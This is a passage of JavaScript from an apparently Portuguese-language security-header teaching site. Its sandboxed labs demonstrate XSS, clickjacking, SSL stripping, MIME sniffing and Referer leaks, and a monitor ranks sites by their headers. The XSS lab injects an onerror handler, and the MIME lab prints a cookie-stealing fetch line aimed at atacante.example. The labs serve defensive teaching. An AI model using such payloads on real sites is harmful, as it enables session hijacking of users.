    var box = $('#labRes'); box.innerHTML = '<div class="res' + (bom ? '' : ' treme') + '" style="--c:' + (bom ? '#34d399' : '#f87171') + '"><h4>' + titulo + '</h4><p>' + txt + '</p>' +
      '<p style="margin-top:8px"><button class="link-demo" data-mon="' + LAB.id + '">Quem do monitor tem essa proteção? →</button></p></div>';
  }
  $('#labRes').addEventListener('click', function (e) { var b = e.target.closest('[data-mon]'); if (b) { FILTRO.cab = { xss: 'csp', click: 'frame', hsts: 'hsts', mime: 'nosniff', referer: 'referrer' }[b.dataset.mon]; abrirAba('monitor'); } });
  function passo(box, n, txt, cor) { var d = document.createElement('div'); d.className = 'passo-l'; if (cor) d.style.setProperty('--c', cor); d.innerHTML = '<i>' + n + '</i><span>' + txt + '</span>'; box.appendChild(d); }
  function atores(lista) { return '<div class="fluxo">' + lista.map(function (a, i) { return '<div class="ator" id="at' + i + '"><span class="em">' + a[0] + '</span><b>' + a[1] + '</b><br><span class="mut">' + a[2] + '</span></div>'; }).join('') + '</div><div class="passos" id="passos"></div>'; }
  function marca(i, cls) { $$('.ator').forEach(function (a, k) { a.classList.remove('ativo', 'mau'); if (k === i) a.classList.add(cls || 'ativo'); }); }

  var MONTA = {}, RODA = {};
  /* XSS: CSP real num frame isolado (sandbox sem allow-same-origin) */
  var CSP_LAB = "script-src 'nonce-blog123'; object-src 'none'; base-uri 'none'";
  MONTA.xss = function () {
    var p = $('#labProt').checked;
    $('#labPalco').innerHTML = '<div class="navegador"><div class="barra-url"><i>🔒</i>https://blog.example/post?id=7</div><div id="xssHost"></div></div>' +
      '<p class="mut" style="margin:10px 0 0">Um visitante deixou um comentário com uma imagem quebrada cujo <code>onerror</code> roda código. ' + (p ? 'A página traz a CSP <code>' + esc(CSP_LAB) + '</code>: só roda script com o nonce do blog.' : 'A página não tem CSP.') + '</p>';
    poeFrame('<!doctype html><html><head><meta charset="utf-8"><style>body{font:14px system-ui;margin:12px;color:#0f172a}.c{border:1px solid #e2e8f0;border-radius:8px;padding:8px;margin:6px 0}#alvo div{margin-top:6px;padding:6px 8px;border-radius:6px}.hack{background:#fee2e2;color:#b91c1c}.ok{background:#dcfce7;color:#166534}</style></head><body><b>Blog Exemplo</b> · comentários<div class="c"><b>ana</b>: Ótimo post!</div><div class="c"><b>visitante</b>: Adorei 😍</div><div id="alvo"></div></body></html>');
  };
  // o frame recebe o conteúdo antes de entrar na página (trocar o srcdoc de um frame recém-criado pode deixá-lo em branco)
  function poeFrame(html) { var f = document.createElement('iframe'); f.className = 'lab-frame'; f.id = 'xssFrame'; f.setAttribute('sandbox', 'allow-scripts'); f.title = 'Blog de exemplo'; f.srcdoc = html; $('#xssHost').innerHTML = ''; $('#xssHost').appendChild(f); }
  var xssRes = null;
  window.addEventListener('message', function (e) {
    var f = $('#xssFrame'); if (!f || e.source !== f.contentWindow || !xssRes || !e.data || e.data.lab !== 'xss') return;
    if (e.data.ataque) xssRes.ataque = true;
    if (e.data.legit && !xssRes.legit) { xssRes.legit = true; limparTimers(); depois(300, xssFim); } // o script do blog sempre roda: espera um instante pelo do atacante
  });
  function xssFim() {
    if (xssRes.ataque) resultado(false, '☠ O script do atacante rodou', 'Sem CSP, qualquer código que entrar na página roda com os mesmos poderes do site: ler cookies sem HttpOnly, fazer pedidos em nome do usuário, trocar o conteúdo.');
    else if (xssRes.legit) resultado(true, '🛡️ A CSP bloqueou o ataque, e o script do blog continuou funcionando', 'O seu navegador recusou o <code>onerror</code> injetado porque ele não tem o nonce. O console do navegador registra a violação: é a CSP trabalhando.');
    else $('#labRes').innerHTML = '<div class="res" style="--c:#fbbf24"><h4>O frame de teste não carregou</h4><p>Clique de novo em Executar o ataque.</p></div>';
  }
  RODA.xss = function (p) {
    MONTA.xss(); xssRes = {};
    var ataque = "parent.postMessage({lab:'xss',ataque:1},'*');var d=document.createElement('div');d.className='hack';d.textContent='☠ Script do atacante rodou: leria o cookie de sessão e mandaria para atacante.example';document.getElementById('alvo').appendChild(d)";
    poeFrame('<!doctype html><html><head><meta charset="utf-8">' + (p ? '<meta http-equiv="Content-Security-Policy" content="' + CSP_LAB + '">' : '') +
      '<style>body{font:14px system-ui;margin:12px;color:#0f172a}.c{border:1px solid #e2e8f0;border-radius:8px;padding:8px;margin:6px 0}#alvo div{margin-top:6px;padding:6px 8px;border-radius:6px}.hack{background:#fee2e2;color:#b91c1c}.ok{background:#dcfce7;color:#166534}</style></head><body>' +
      '<b>Blog Exemplo</b> · comentários<div class="c"><b>ana</b>: Ótimo post!</div><div class="c"><b>visitante</b>: Adorei 😍 <img src="data:," alt="" style="width:1px;height:1px" onerror="' + ataque + '"></div><div id="alvo"></div>' +
      '<script nonce="blog123">setTimeout(function(){parent.postMessage({lab:\'xss\',legit:1},\'*\');var d=document.createElement(\'div\');d.className=\'ok\';d.textContent=\'✓ Script legítimo do blog rodou (contador de visitas)\';document.getElementById(\'alvo\').appendChild(d)},200)<\/script></body></html>');
    $("#labRes").innerHTML = "<p class=\"mut\" style=\"margin-top:12px\">⏳ Abrindo a página do blog no frame isolado…</p>";
    depois(8000, xssFim);
  };
  /* Clickjacking */
  MONTA.click = function () {
    var p = $('#labProt').checked;
    $('#labPalco').innerHTML = '<div class="navegador"><div class="barra-url"><i>⚠️</i>https://premios-gratis.example</div><div class="conteudo" id="ckBox" style="min-height:190px">' +
      '<div class="isca"><div class="premio" style="height:48px">🎁</div><div style="height:22px;font-weight:700">Você ganhou um celular!</div><button class="btn-isca" id="ckIsca">Resgatar meu prêmio</button></div>' +
      '<div class="camada' + (p ? ' recusada' : '') + '" id="ckCamada" style="opacity:0;pointer-events:' + (p ? 'none' : 'auto') + '">' + (p ? '<div>🚫 <b>banco.example</b> recusou a conexão.<br><span style="font-size:12px">O navegador não exibe a página dentro de um frame.</span></div>' :
      '<div style="padding:18px 10px"><div style="height:48px;display:grid;place-items:center" class="bco">🏦 Banco Exemplo</div><div style="height:22px;font-size:13px">Transferir R$ 5.000 para a conta 0042-9?</div><button class="btn-bco" id="ckBanco">Confirmar transferência</button></div>') + '</div>' +
      '<div id="cursor" style="position:absolute;left:8%;top:80%;font-size:22px;transition:left .9s ease,top .9s ease;pointer-events:none;z-index:3" hidden>👆</div></div></div>' +
      '<div class="slider"><span>Ver a camada escondida</span><input type="range" id="ckOpa" min="0" max="80" value="0"><span id="ckOpaV">0%</span></div>';
    $('#ckOpa').addEventListener('input', function () { $('#ckCamada').style.opacity = this.value / 100; $('#ckOpaV').textContent = this.value + '%'; });
    $('#ckBox').addEventListener('click', function (e) {
      if (e.target.id === 'ckBanco') resultado(false, '💸 Transferência confirmada no banco, sem você ver', 'Você achou que clicou em "Resgatar meu prêmio", mas o clique caiu no botão do banco carregado por baixo, invisível e com a sua sessão aberta.');
      else if (e.target.id === 'ckIsca') resultado(true, '🛡️ O clique ficou no site de prêmios', 'Com X-Frame-Options: DENY (ou CSP frame-ancestors \'none\'), o navegador se recusa a exibir o banco dentro do frame do atacante. Não há nada escondido para receber o clique.');
    });
  };
  RODA.click = function () {
    MONTA.click(); var c = $('#cursor'), b = $('#ckIsca'), box = $('#ckBox'); c.hidden = false;
    depois(80, function () { var rb = b.getBoundingClientRect(), rx = box.getBoundingClientRect(); c.style.left = (rb.left - rx.left + rb.width / 2 - 6) + 'px'; c.style.top = (rb.top - rx.top + rb.height / 2 - 4) + 'px'; });
    depois(1100, function () { var rb = b.getBoundingClientRect(), el = document.elementFromPoint(rb.left + rb.width / 2, rb.top + rb.height / 2); if (el && box.contains(el)) el.click(); else b.click(); c.style.transform = 'scale(.8)'; });
  };
  /* HSTS */
  MONTA.hsts = function () {
    var p = $('#labProt').checked;
    $('#labPalco').innerHTML = '<div class="palco">' + atores([['🧑‍💻', 'Você', 'no café, digita banco.example'], ['📶', 'Wi-Fi "Cafe_Gratis"', 'rede do atacante'], ['🏦', 'banco.example', 'site verdadeiro']]) + '</div>' +
      '<div class="opcoes-lab"><label><input type="checkbox" id="hPrim"' + (MONTA.hPrim ? ' checked' : '') + '> É a primeira visita a este site</label>' + (p ? '<label><input type="checkbox" id="hPre"' + (MONTA.hPre ? ' checked' : '') + '> Site na lista de pré-carga (preload)</label>' : '') + '</div>';
    $('#labPalco').onchange = function (e) { if (e.target.id === 'hPrim') MONTA.hPrim = e.target.checked; if (e.target.id === 'hPre') MONTA.hPre = e.target.checked; $('#labRes').innerHTML = ''; };
  };
  RODA.hsts = function (p) {
    MONTA.hsts(); var box = $('#passos'), protegido = p && (!MONTA.hPrim || MONTA.hPre), seq;
    if (protegido) seq = [[0, 'O navegador lembra do HSTS' + (MONTA.hPrim ? ' (veio de fábrica na lista de pré-carga)' : '') + ' e troca para <code>https://banco.example</code> antes de sair (307 Internal Redirect).', '#34d399'], [1, 'O pedido passa pelo Wi-Fi já criptografado (TLS): o atacante só vê bytes embaralhados.', '#34d399'], [1, 'Se o atacante apresentar um certificado falso, o navegador bloqueia e não oferece "continuar mesmo assim".', '#34d399'], [2, 'A conexão segura chega ao banco verdadeiro.', '#34d399']];
    else seq = [[0, 'O navegador pede <code>http://banco.example</code>, sem criptografia.', '#fbbf24'], [1, 'O atacante intercepta o pedido em texto aberto.', '#f87171'], [2, 'Ele busca a página real por HTTPS e devolve para você em HTTP, trocando os links https por http' + (p ? ' e apagando o cabeçalho HSTS' : '') + '.', '#f87171'], [1, 'Você digita usuário e senha: eles passam em texto aberto pelo atacante.', '#f87171']];
    seq.forEach(function (s, i) { depois(700 * (i + 1), function () { marca(s[0], s[2] === '#f87171' ? 'mau' : 'ativo'); passo(box, i + 1, s[1], s[2]); }); });
    depois(700 * (seq.length + 1), function () {
      if (protegido) resultado(true, '🛡️ O Wi-Fi falso não viu nada', 'Com HSTS o navegador nunca fala HTTP com este site. ' + (MONTA.hPrim ? 'A lista de pré-carga cobre até a primeira visita.' : 'Para proteger também a primeira visita, use includeSubDomains, preload e inscreva o domínio em hstspreload.org.'));
      else resultado(false, '🔓 Senha capturada: ana.silva / ••••••••', p ? 'O HSTS só passa a valer depois que o navegador recebe o cabeçalho numa visita segura. Na primeira visita, sem a lista de pré-carga, o atacante ainda consegue rebaixar a conexão.' : 'Sem HSTS, basta o primeiro pedido sair em HTTP para o atacante se colocar no meio (SSL stripping). O cadeado nunca aparece e quase ninguém percebe.');
    });
  };
  /* MIME */
  MONTA.mime = function () {
    var p = $('#labProt').checked;
    $('#labPalco').innerHTML = '<div class="palco">' + atores([['🦹', 'Atacante', 'envia avatar.png'], ['🗄️', 'forum.example', 'guarda e serve o arquivo'], ['🧑‍💻', 'Vítima', 'abre a página do perfil']]) +
      '<pre class="codigo" style="margin-top:12px;max-height:none">GET /uploads/avatar.png\nHTTP/2 200\nContent-Type: image/png' + (p ? '\nX-Content-Type-Options: nosniff' : '') + '\n\n<span style="color:#fca5a5">fetch("https://atacante.example/?c="+document.cookie)</span>   ← o "PNG" é só texto JavaScript</pre></div>' +
      '<div class="opcoes-lab"><label><input type="checkbox" id="mAntigo"' + (MONTA.mAntigo !== false ? ' checked' : '') + '> Vítima usa um navegador antigo (comum em sistemas legados)</label></div>';
    $('#labPalco').onchange = function (e) { if (e.target.id === 'mAntigo') MONTA.mAntigo = e.target.checked; $('#labRes').innerHTML = ''; };
  };
  RODA.mime = function (p) {
    MONTA.mime(); var box = $('#passos'), antigo = MONTA.mAntigo !== false, roda = !p && antigo;
    var seq = [[0, 'O atacante envia um "avatar" que é, na verdade, um script. O fórum só confere a extensão .png.', '#fbbf24'], [0, 'Num comentário, ele insere <code>&lt;script src="/uploads/avatar.png"&gt;</code>. Como o arquivo é do próprio site, até uma CSP com <code>\'self\'</code> deixa passar.', '#fbbf24'],
      [2, 'O navegador da vítima baixa o arquivo declarado como <code>image/png</code>.', '#38bdf8'],
      roda ? [2, 'Sem nosniff, o navegador antigo "fareja" o conteúdo, conclui que é JavaScript e executa.', '#f87171'] : [2, p ? 'Com nosniff, o navegador respeita o tipo declarado: imagem não roda como script.' : 'Este navegador moderno já recusa scripts servidos como imagem, mas a decisão é dele: outros tipos passam.', '#34d399']];
    seq.forEach(function (s, i) { depois(700 * (i + 1), function () { marca(s[0], s[2] === '#f87171' ? 'mau' : 'ativo'); passo(box, i + 1, s[1], s[2]); }); });
    depois(700 * (seq.length + 1), function () {
      if (roda) resultado(false, '☠ O "avatar" rodou como script', 'O cookie de sessão da vítima foi para o atacante. Validar só a extensão do upload não basta: o servidor precisa mandar nosniff e o tipo correto.');
      else resultado(true, '🛡️ O arquivo ficou sendo só uma imagem quebrada', p ? 'X-Content-Type-Options: nosniff tira do navegador a decisão de adivinhar o tipo. Vale para todos os navegadores e para scripts e estilos.' : 'Desta vez o navegador moderno salvou, mas sem nosniff a proteção depende de cada navegador. Ligue a proteção e teste com o navegador antigo.');
    });
  };
  /* Referer: regras oficiais da especificação Referrer Policy */
  var POLS = ['no-referrer', 'no-referrer-when-downgrade', 'same-origin', 'origin', 'strict-origin', 'origin-when-cross-origin', 'strict-origin-when-cross-origin', 'unsafe-url'];
  function referer(pol, de, para) {
    var a = new URL(de), b = new URL(para), mesmo = a.origin === b.origin, rebaixa = a.protocol === 'https:' && b.protocol === 'http:';
    var completo = a.origin + a.pathname + a.search, origem = a.origin + '/';
    return { 'no-referrer': '', 'no-referrer-when-downgrade': rebaixa ? '' : completo, 'same-origin': mesmo ? completo : '', 'origin': origem, 'strict-origin': rebaixa ? '' : origem,
      'origin-when-cross-origin': mesmo ? completo : origem, 'strict-origin-when-cross-origin': mesmo ? completo : rebaixa ? '' : origem, 'unsafe-url': completo }[pol];
  }
  var DESTINOS = [['Link interno', 'https://banco.example/ajuda'], ['Pixel de anúncio', 'https://anuncios.example/pixel.gif'], ['Imagem em HTTP', 'http://cdn-antigo.example/logo.gif']];
  MONTA.referer = function () {
    var p = $('#labProt').checked, pol = MONTA.rPol && (p ? MONTA.rPol !== 'unsafe-url' : MONTA.rPol === 'unsafe-url') ? MONTA.rPol : p ? 'strict-origin-when-cross-origin' : 'unsafe-url';
    MONTA.rPol = pol;
    $('#labPalco').innerHTML = '<div class="duo" style="margin-top:0"><label><span class="mut">Página em que o usuário está</span><input type="text" id="rDe" value="' + esc(MONTA.rDe || 'https://banco.example/redefinir-senha?token=8f3a9c2e&email=ana@exemplo.example') + '" spellcheck="false"></label>' +
      '<label><span class="mut">Referrer-Policy</span><select id="rPol">' + POLS.map(function (x) { return '<option' + (x === pol ? ' selected' : '') + '>' + x + '</option>'; }).join('') + '</select></label></div><div id="rTab"></div>';
    var tab = function (voa) {
      var de = $('#rDe').value, pol = $('#rPol').value, ok = true, linhas;
      try { new URL(de); } catch (e) { ok = false; }
      linhas = ok ? DESTINOS.map(function (d, i) { var v = referer(pol, de, d[1]), vaza = v && /[?&]/.test(v) && new URL(d[1]).origin !== new URL(de).origin; return '<tr class="' + (voa ? 'voa' : '') + '" style="animation-delay:' + i * 250 + 'ms"><td><b>' + d[0] + '</b><br><span class="mut">' + d[1] + '</span></td><td class="v ' + (!v ? 'nada' : vaza ? 'vaza' : '') + '">' + (v ? esc(v) : '(nada enviado)') + '</td></tr>'; }).join('') : '<tr><td colspan="2" class="mut">Endereço inválido.</td></tr>';
      $('#rTab').innerHTML = '<table class="ref-tab"><tr><th>Destino</th><th>Cabeçalho Referer recebido</th></tr>' + linhas + '</table>';
    };
    tab(false);
    $('#labPalco').oninput = function (e) { if (e.target.id === 'rDe') MONTA.rDe = e.target.value; tab(false); };
    $('#labPalco').onchange = function (e) { if (e.target.id !== 'rPol') return; MONTA.rPol = e.target.value; var ruim = e.target.value === 'unsafe-url'; if ($('#labProt').checked === ruim) { $('#labProt').checked = !ruim; protTxt(); } tab(true); $('#labRes').innerHTML = ''; };
  };
  RODA.referer = function () {
    var de = $('#rDe').value, pol = $('#rPol').value, vaz = 0;
    $$('#rTab tr').forEach(function (r, i) { if (i) { r.classList.remove('voa'); void r.offsetWidth; r.classList.add('voa'); } });
    try { DESTINOS.forEach(function (d) { var v = referer(pol, de, d[1]); if (v && /[?&]/.test(v) && new URL(d[1]).origin !== new URL(de).origin) vaz++; }); } catch (e) { return; }
    depois(900, function () {
      if (vaz) resultado(false, '🔓 O token vazou para ' + vaz + ' site(s) de terceiros', 'Com <code>' + pol + '</code>, o endereço completo, com token e e-mail, vai para o anúncio' + (vaz > 1 ? ' e até para uma imagem em HTTP, que qualquer um na rede lê' : '') + '. Quem tiver o token pode redefinir a senha.');
      else resultado(true, '🛡️ Nenhum dado sensível saiu do site', 'Com <code>' + pol + '</code>, terceiros recebem no máximo a origem (<code>https://banco.example/</code>), sem caminho nem parâmetros.');
    });
  };

  /* =================== 4. Monitor =================== */
  var FILTRO = { setor: null, cab: null };
  var FCABS = [['hsts', 'Sem HSTS completo'], ['csp', 'Sem CSP forte'], ['frame', 'Sem anti-clickjacking'], ['nosniff', 'Sem nosniff'], ['referrer', 'Sem Referrer-Policy'], ['permissions', 'Sem Permissions-Policy']];
  function variacao(id) { var h = AV[id]; if (!h[ULT] || ULT < 1 || !h[ULT - 1]) return null; return h[ULT].nota - h[ULT - 1].nota; }
  function linhasMon() {
    var l = D.sites.map(function (s) { return { s: s, r: AV[s.id][ULT], v: variacao(s.id) }; });
    if (FILTRO.setor) l = l.filter(function (x) { return x.s.setor === FILTRO.setor; });
    if (FILTRO.cab) l = l.filter(function (x) { return x.r && x.r.checks.filter(function (c) { return c.id === FILTRO.cab; })[0].estado !== 'ok'; });
    var o = $('#ordem').value;
    l.sort(function (a, b) { if (!a.r !== !b.r) return a.r ? -1 : 1; if (!a.r) return a.s.nome.localeCompare(b.s.nome); return o === 'nome' ? a.s.nome.localeCompare(b.s.nome) : o === 'var' ? (b.v || 0) - (a.v || 0) || b.r.nota - a.r.nota : b.r.nota - a.r.nota || a.s.nome.localeCompare(b.s.nome); });
    return l;
  }
  function renderMonitor(varrer) {
    if (!D) return;
    var dia = D.historico[ULT], lidos = D.sites.filter(function (s) { return AV[s.id][ULT]; }), rs = lidos.map(function (s) { return AV[s.id][ULT]; });
    var media = rs.length ? Math.round(rs.reduce(function (a, r) { return a + r.nota; }, 0) / rs.length) : 0;
    var minDias = rs.filter(function (r) { return r.dias != null; }).sort(function (a, b) { return a.dias - b.dias; })[0];
    $('#fonteDados').innerHTML = '<span class="pto' + (D.fonte === 'local' ? ' local' : '') + '"></span>' + (D.fonte === 'auto' ? '<b>Atualizado automaticamente</b> em ' + dataBr(D.gerado, true) + ' (GitHub Actions, todo dia às 07:37)' : '<b>Cópia local</b> de ' + dataBr(D.gerado, true) + ' (a fonte automática não respondeu)') + ' · ' + D.sites.length + ' sites · histórico de ' + D.historico.length + ' dia(s), desde ' + dataBr(D.historico[0].data);
    var k = [['Sites lidos', lidos.length + '/' + D.sites.length, 'responderam hoje', '#38bdf8'], ['Nota média', media, 'de 100', PT.COR[media >= 85 ? 'A' : media >= 70 ? 'B' : media >= 55 ? 'C' : media >= 40 ? 'D' : 'F']],
      ['HSTS de 1 ano', rs.filter(function (r) { return r.checks[0].pts >= 20; }).length, 'dos sites lidos', '#34d399'], ['CSP forte', rs.filter(function (r) { return r.checks[1].pts >= 21; }).length, 'controla scripts de verdade', '#a78bfa'],
      ['Certificado mais próximo', minDias ? minDias.dias + ' d' : '–', 'até vencer', minDias && minDias.dias < 30 ? '#fbbf24' : '#34d399']];
    $('#kpisMon').innerHTML = k.map(function (x) { return '<div class="kpi" style="--c:' + x[3] + '"><small>' + x[0] + '</small><b style="color:' + x[3] + '" data-n="' + x[1] + '">' + x[1] + '</b><div class="det">' + x[2] + '</div></div>'; }).join('');
    $$('#kpisMon b').forEach(function (b) { var n = b.dataset.n; if (/^\d+$/.test(n)) { b._v = 0; contar(b, +n, 900); } });
    var setores = D.sites.map(function (s) { return s.setor; }).filter(function (s, i, a) { return a.indexOf(s) === i; });
    $('#filtroSetor').innerHTML = ['Todos'].concat(setores).map(function (s) { var sel = s === 'Todos' ? !FILTRO.setor : FILTRO.setor === s; return '<button class="chip-b' + (sel ? ' sel' : '') + '" data-setor="' + esc(s) + '">' + esc(s) + '</button>'; }).join('');
    $('#filtroCab').innerHTML = FCABS.map(function (c) { return '<button class="chip-b' + (FILTRO.cab === c[0] ? ' sel' : '') + '" data-fcab="' + c[0] + '">' + c[1] + '</button>'; }).join('');
    renderRanking(varrer); renderMapa(varrer); renderHist(); renderMud();
  }
  function renderRanking(varrer) {
    var l = linhasMon();
    $('#ranking').innerHTML = l.length ? l.map(function (x, i) {
      var r = x.r, v = x.v, voce = x.s.id === 'portfolio';
      if (!r) { var p = perfil(x.s.id); return '<div class="rk sem"><span class="pos">–</span><span class="g" style="--c:#2a3448;color:var(--muted)">?</span><span class="nm"><b>' + esc(x.s.nome) + '</b><small>' + esc(x.s.host) + '</small></span><span class="mut">Sem leitura: ' + (p && p.erro === 'certificado' ? 'o coletor não conseguiu validar a cadeia do certificado' : p && p.erro === 'tempo' ? 'não respondeu a tempo' : 'o site não respondeu ao coletor') + '</span><span></span></div>'; }
      return '<div class="rk' + (voce ? ' voce' : '') + '" data-site="' + x.s.id + '" style="animation-delay:' + (varrer ? i * 60 : i * 25) + 'ms"><span class="pos">' + (i + 1) + '</span><span class="g" style="--c:' + PT.COR[r.grade] + ';background:' + PT.COR[r.grade] + '">' + r.grade + '</span><span class="nm"><b>' + esc(x.s.nome) + '</b><small>' + esc(x.s.host) + ' · ' + esc(x.s.setor) + '</small></span>' +
        '<div class="barra" style="--c:' + PT.COR[r.grade] + '"><i data-w="' + r.nota + '%"></i></div><span class="var" style="color:' + (v > 0 ? 'var(--ok)' : v < 0 ? 'var(--bad)' : 'var(--muted)') + '" title="Variação desde a leitura anterior">' + (v == null ? r.nota : (v > 0 ? '▲' : v < 0 ? '▼' : '=') + ' ' + r.nota) + '</span></div>';
    }).join('') : '<p class="mut">Nenhum site com esse filtro. 🎉</p>';
    if (varrer) { var rows = $$('#ranking .rk:not(.sem)'); rows.forEach(function (row, i) { setTimeout(function () { var b = row.querySelector('[data-w]'); if (b) b.style.width = b.dataset.w; }, REDUZ ? 0 : 300 + i * 140); }); }
    else larguras($('#ranking'));
  }
  var COLS = [['hsts', 'HSTS'], ['csp', 'CSP'], ['frame', 'Frame'], ['nosniff', 'nosniff'], ['referrer', 'Referrer'], ['permissions', 'Permissions'], ['coop', 'COOP'], ['corp', 'CORP']];
  var DEMO_COL = { hsts: 'hsts', csp: 'xss', frame: 'click', nosniff: 'mime', referrer: 'referer' };
  function renderMapa(varrer) {
    var l = linhasMon();
    var h = '<tr><th>Site</th><th title="HTTP redireciona para HTTPS">http→https</th>' + COLS.map(function (c) { return '<th data-demo="' + (DEMO_COL[c[0]] || '') + '" title="' + (DEMO_COL[c[0]] ? 'Ver o ataque' : '') + '">' + c[1] + '</th>'; }).join('') + '<th>TLS</th><th>Certificado</th><th>Nota</th></tr>';
    l.forEach(function (x) {
      var r = x.r, oc = varrer ? ' oculto' : '';
      if (!r) { h += '<tr><td class="nm">' + esc(x.s.nome) + '</td><td class="nd" colspan="' + (COLS.length + 4) + '">sem leitura hoje</td></tr>'; return; }
      var red = r.http === true ? ['ok', '✓', 'Redireciona'] : r.http === false ? ['falta', '✗', 'Responde em HTTP sem redirecionar'] : ['nd', '·', 'Porta 80 fechada'];
      h += '<tr data-site="' + x.s.id + '"><td class="nm">' + esc(x.s.nome) + '</td><td class="' + red[0] + oc + '" data-tip="' + esc(red[2]) + '">' + red[1] + '</td>' +
        COLS.map(function (c) { var k = r.checks.filter(function (z) { return z.id === c[0]; })[0]; return '<td class="' + k.estado + oc + '" data-tip="' + esc('<b>' + k.nome + ' · ' + k.pts + '/' + k.peso + '</b>' + (k.valor ? esc(k.valor).slice(0, 300) : 'ausente') + (k.obs ? '<br><span class="mut">' + esc(k.obs) + '</span>' : '')) + '">' + ICON[k.estado] + '</td>'; }).join('') +
        '<td class="' + (r.tls ? (/1\.3/.test(r.tls.versao) ? 'ok' : 'parcial') : 'nd') + oc + '">' + (r.tls ? r.tls.versao.replace('TLSv', '') : '?') + '</td>' +
        '<td class="' + (r.dias == null ? 'nd' : r.dias < 15 ? 'falta' : r.dias < 30 ? 'parcial' : 'ok') + oc + '" data-tip="' + esc(r.tls && r.tls.vence ? 'Vence em ' + dataBr(r.tls.vence) + (r.tls.emissor ? ' · ' + r.tls.emissor : '') : '') + '">' + (r.dias == null ? '?' : r.dias + 'd') + '</td>' +
        '<td class="' + oc + '" style="color:' + PT.COR[r.grade] + '">' + r.grade + '</td></tr>';
    });
    $('#mapa').innerHTML = h;
    if (varrer) {
      var rows = $$('#mapa tr[data-site]');
      rows.forEach(function (row, i) {
        setTimeout(function () {
          rows.forEach(function (r) { r.classList.remove('lendo'); }); row.classList.add('lendo');
          row.querySelectorAll('.oculto').forEach(function (td, j) { setTimeout(function () { td.classList.remove('oculto'); }, REDUZ ? 0 : j * 35); });
          if (i === rows.length - 1) setTimeout(function () { row.classList.remove('lendo'); var rs = linhasMon().filter(function (x) { return x.r; }); toast('✅ Varredura concluída', rs.length + ' sites · nota média ' + Math.round(rs.reduce(function (a, x) { return a + x.r.nota; }, 0) / Math.max(rs.length, 1)) + '.', '#34d399', 3000); $('#varrer').disabled = false; }, 600);
        }, REDUZ ? 0 : 300 + i * 140);
      });
      if (!rows.length) $('#varrer').disabled = false;
    }
  }
  $('#mapa').addEventListener('mousemove', function (e) { var td = e.target.closest('[data-tip]'); dica(e, td && td.dataset.tip ? td.dataset.tip : null); });
  $('#mapa').addEventListener('mouseleave', function () { dica(null, null); });
  $('#mapa').addEventListener('click', function (e) {
    var th = e.target.closest('th[data-demo]'); if (th && th.dataset.demo) { abrirAba('lab'); abrirLab(th.dataset.demo); return; }
    var tr = e.target.closest('tr[data-site]'); if (tr) { abrirAba('auditor'); auditarSite(tr.dataset.site); }
  });
  $('#ranking').addEventListener('click', function (e) { var r = e.target.closest('.rk[data-site]'); if (r) { abrirAba('auditor'); auditarSite(r.dataset.site); window.scrollTo({ top: $('#resAud').offsetTop - 70, behavior: REDUZ ? 'auto' : 'smooth' }); } });
  $('#monitor').addEventListener('click', function (e) {
    var s = e.target.closest('[data-setor]'), c = e.target.closest('[data-fcab]');
    if (s) { FILTRO.setor = s.dataset.setor === 'Todos' ? null : s.dataset.setor; renderMonitor(false); }
    if (c) { FILTRO.cab = FILTRO.cab === c.dataset.fcab ? null : c.dataset.fcab; renderMonitor(false); }
  });
  $('#ordem').addEventListener('change', function () { renderRanking(false); renderMapa(false); });
  $('#varrer').addEventListener('click', function () { this.disabled = true; renderRanking(true); renderMapa(true); });
  function renderHist() {
    var sel = $('#histSite');
    if (!sel.options.length) sel.innerHTML = '<option value="">Média dos sites</option>' + D.sites.map(function (s) { return '<option value="' + s.id + '"' + (s.id === 'portfolio' ? '' : '') + '>' + esc(s.nome) + '</option>'; }).join('');
    var id = sel.value, n = D.historico.length;
    var pts = D.historico.map(function (dia, k) {
      if (id) { var r = AV[id][k]; return r ? r.nota : null; }
      var rs = D.sites.map(function (s) { return AV[s.id][k]; }).filter(Boolean); return rs.length ? Math.round(rs.reduce(function (a, r) { return a + r.nota; }, 0) / rs.length) : null;
    });
    var X0 = 40, X1 = 580, Y0 = 14, Y1 = 186, x = function (k) { return n === 1 ? (X0 + X1) / 2 : X0 + k / (n - 1) * (X1 - X0); }, y = function (v) { return Y1 - v / 100 * (Y1 - Y0); };
    var h = '';
    [[95, 'A+'], [85, 'A'], [70, 'B'], [55, 'C'], [40, 'D']].forEach(function (g) { h += '<line x1="' + X0 + '" x2="' + X1 + '" y1="' + y(g[0]) + '" y2="' + y(g[0]) + '" stroke="#1f2a3d" stroke-dasharray="2 4"/><text x="' + (X0 - 8) + '" y="' + (y(g[0]) + 4) + '" text-anchor="end" font-size="11" fill="' + PT.COR[g[1]] + '" font-family="Consolas,monospace">' + g[1] + '</text>'; });
    h += '<line x1="' + X0 + '" x2="' + X1 + '" y1="' + Y1 + '" y2="' + Y1 + '" stroke="#2a3448"/>';
    var seg = pts.map(function (v, k) { return v == null ? null : x(k) + ',' + y(v); }).filter(Boolean);
    if (seg.length > 1) h += '<polyline points="' + seg.join(' ') + '" fill="none" stroke="#34d399" stroke-width="2.2" stroke-linejoin="round" class="linha-h"/>';
    pts.forEach(function (v, k) { if (v == null) return; var ult = k === n - 1; h += '<circle cx="' + x(k) + '" cy="' + y(v) + '" r="' + (ult ? 5 : 3.5) + '" fill="#34d399" stroke="#111827" stroke-width="2"><title>' + dataBr(D.historico[k].data) + ': ' + v + '</title></circle>' + (ult || n <= 8 ? '<text x="' + x(k) + '" y="' + (y(v) - 10) + '" text-anchor="middle" font-size="11.5" fill="#c9cfdb" font-family="Consolas,monospace">' + v + '</text>' : ''); });
    var marcas = n <= 7 ? D.historico.map(function (d, k) { return k; }) : [0, Math.floor((n - 1) / 2), n - 1];
    marcas.forEach(function (k) { h += '<text x="' + x(k) + '" y="' + (Y1 + 18) + '" text-anchor="middle" font-size="11" fill="#8b93a7" font-family="Consolas,monospace">' + dataBr(D.historico[k].data) + '</text>'; });
    $('#hist').innerHTML = h;
    $('#histSub').textContent = n === 1 ? 'A coleta começou em ' + dataBr(D.historico[0].data) + ': a cada dia entra um ponto novo (até 30).' : n + ' leituras diárias.';
    var lh = $('#hist .linha-h'); if (lh && !REDUZ) { var L = lh.getTotalLength(); lh.style.strokeDasharray = L; lh.style.strokeDashoffset = L; lh.getBoundingClientRect(); lh.style.transition = 'stroke-dashoffset 1.2s ease'; lh.style.strokeDashoffset = 0; }
  }
  $('#histSite').addEventListener('change', renderHist);
  function renderMud() {
    var cont = 0;
